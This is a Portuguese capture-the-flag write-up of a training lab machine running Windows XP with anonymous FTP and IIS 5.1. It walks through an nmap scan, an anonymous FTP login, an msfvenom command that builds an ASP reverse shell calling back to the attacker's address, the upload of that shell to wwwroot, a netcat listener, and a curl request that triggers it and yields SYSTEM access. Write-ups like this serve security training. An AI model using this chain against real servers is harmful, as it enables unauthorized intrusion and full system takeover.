# Maq128 - Servidor FTP — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Fácil
- **Alvo:** `192.168.10.128`
- **Data:** 05/02/2026 *(extraída do log do Nmap)*

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap`:

```bash
nmap -sSV 192.168.10.128
```

```text
Starting Nmap 7.98 ( https://nmap.org ) at 2026-02-05 17:28 -0300
Nmap scan report for 192.168.10.128
PORT     STATE  SERVICE    VERSION
21/tcp   open   ftp        Microsoft ftpd
80/tcp   open   http       Microsoft IIS httpd 5.1
443/tcp  open   https?
3389/tcp open   tcpwrapped
Service Info: OS: Windows
```

## 2. Enumeração FTP e Upload de Payload

Por se tratar de um servidor Windows com FTP e IIS `5.1` (suporte a `.asp`), testei o login anônimo no FTP:

```text
ftp 192.168.10.128
Name: anonymous
230 Anonymous user logged in.
```

Listando o diretório, encontrei a pasta `wwwroot`, acessível diretamente pelo servidor web HTTP.

Gerei uma *reverse shell* em formato `.asp` com o `msfvenom`:

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.100.2 LPORT=4444 -f asp > reverse.asp
```

Em seguida, enviei o arquivo para `wwwroot` via comando `put` do FTP (`revshell2.asp`).

## 3. Exploração e Captura da Flag

Com o *listener* ativo na minha máquina (`rlwrap nc -lvnp 4455`, ajustando a porta correspondente ao payload), acionei o arquivo via `curl`:

```bash
curl http://192.168.10.128/revshell2.asp
```

Recebi a shell diretamente como `SYSTEM` no Windows XP (`5.1.2600`). Indo até a raiz `C:\`, capturei a flag:

- **Flag:** `<FLAG_REDACTED>`
